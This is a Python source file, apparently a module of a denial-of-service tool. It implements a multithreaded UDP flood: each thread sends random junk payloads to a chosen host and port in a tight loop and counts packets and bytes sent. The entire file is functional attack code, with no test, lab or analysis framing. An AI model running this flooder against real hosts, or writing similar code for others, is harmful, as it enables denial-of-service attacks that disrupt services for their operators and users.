import random
import socket
import threading

from utils.stats import Stats

PAYLOAD_POOL = [
    b"\x00" * 512,
    b"\xff" * 1024,
    b"A" * 1400,
    bytes(random.getrandbits(8) for _ in range(1024)),
]


def _worker(host, port, duration, stats, stop_event):
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    end = None
    while not stop_event.is_set():
        payload = random.choice(PAYLOAD_POOL)
        try:
            sock.sendto(payload, (host, port))
            stats.add(1, len(payload))
        except OSError:
            stats.error()
        if duration:
            if end is None:
                import time
                end = time.time() + duration
            elif time.time() >= end:
                stop_event.set()
                break
    sock.close()


def launch(host, port, threads, duration=None, label="UDP"):
    """Fire a UDP flood. Returns after duration or KeyboardInterrupt."""
    stop_event = threading.Event()
    stats = Stats(label)
    stats.start()

    workers = [
        threading.Thread(
            target=_worker,
            args=(host, port, duration, stats, stop_event),
            daemon=True,
        )
        for _ in range(threads)
    ]
    for w in workers:
        w.start()

    try:
        if duration:
            stop_event.wait(duration)
        else:
            while True:
                import time
                time.sleep(1)
    except KeyboardInterrupt:
        stop_event.set()
    finally:
        stop_event.set()
        for w in workers:
            w.join(timeout=2)
        stats.stop()
        stats.summary()
